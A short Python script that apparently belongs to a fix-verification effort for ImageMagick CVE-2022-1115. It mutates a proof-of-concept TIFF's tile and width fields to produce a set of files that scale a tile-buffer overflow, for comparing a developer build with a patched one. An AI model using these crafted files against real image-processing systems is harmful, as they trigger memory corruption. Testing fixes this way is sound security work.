"""Generate adversarial and width-scan tiled-TIFF probes for
imagemagick.cve-2022-1115 (topic prefix tiftile_).
Usage: python3 scripts/tiftile_bigcase_gen.py POC OUTDIR
Edits the PoC IFD (TileLength, ImageWidth, SamplesPerPixel) to scale the
tile-buffer overflow; used to show the developer 4x build still overflows
and the root build does not.
"""
import struct
import sys

src, out = sys.argv[1], sys.argv[2]
base = bytearray(open(src, 'rb').read())
bo = '<'
off = struct.unpack(bo + 'I', base[4:8])[0]
n = struct.unpack(bo + 'H', base[off:off + 2])[0]
ent = {}
for i in range(n):
    e = off + 2 + i * 12
    tag = struct.unpack(bo + 'H', base[e:e + 2])[0]
    ent[tag] = e


def ss(buf, tag, val):
    struct.pack_into(bo + 'H', buf, ent[tag] + 8, val)


def sl(buf, tag, val):
    struct.pack_into(bo + 'I', buf, ent[tag] + 8, val)


def emit(name, muts):
    b = bytearray(base)
    for fn, tag, val in muts:
        fn(b, tag, val)
    open(out + '/' + name, 'wb').write(bytes(b))
    print('wrote', name)


# TileLength 323, ImageWidth 256, SamplesPerPixel 277
# adversarial scaled overflows (tile length 1)
emit('b10_tilelen1_w600.tif', [(ss, 323, 1), (sl, 256, 600)])
emit('b11_tilelen1_spp60_w100.tif', [(ss, 323, 1), (ss, 277, 60), (sl, 256, 100)])
# width scan at the native tile length 2 (phase-2 reader's width-witness family)
for w in (110, 138, 160, 180, 200, 240):
    emit('bw_tl2_w%03d.tif' % w, [(sl, 256, w)])
# width scan at tile length 1
for w in (110, 138, 160, 200):
    emit('bw_tl1_w%03d.tif' % w, [(ss, 323, 1), (sl, 256, w)])
